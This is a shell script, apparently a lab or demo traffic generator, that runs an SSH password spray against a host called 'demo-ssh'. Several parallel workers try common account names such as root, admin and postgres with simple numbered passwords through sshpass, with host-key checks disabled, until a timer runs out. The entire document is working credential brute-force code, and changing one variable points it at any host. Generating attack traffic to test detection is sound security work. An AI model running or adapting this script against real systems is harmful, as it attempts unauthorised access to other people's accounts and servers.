#!/bin/sh
# A password spray against demo-ssh: many users, common passwords, ATTACK_SECONDS (default 30),
# ATTACK_WORKERS connections at a time. Stops by itself.
HOST=demo-ssh
END=$(( $(date +%s) + ${ATTACK_SECONDS:-30} ))
OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR -o ConnectTimeout=3 -o NumberOfPasswordPrompts=1 -o PubkeyAuthentication=no"
USERS="root admin oracle postgres test ubuntu git jenkins deploy backup"
spray() {
  n=$1
  while [ "$(date +%s)" -lt "$END" ]; do
    # One password against every user, then the next one.
    n=$((n + 1))
    for user in $USERS; do
      [ "$(date +%s)" -lt "$END" ] || break
      SSHPASS="123456$n" timeout 5 sshpass -e ssh $OPTS "$user@$HOST" true 2>/dev/null
    done
  done
}
echo "password spray on $HOST for ${ATTACK_SECONDS:-30} s"
for w in $(seq "${ATTACK_WORKERS:-4}"); do spray "$w" & done
wait
echo "done"
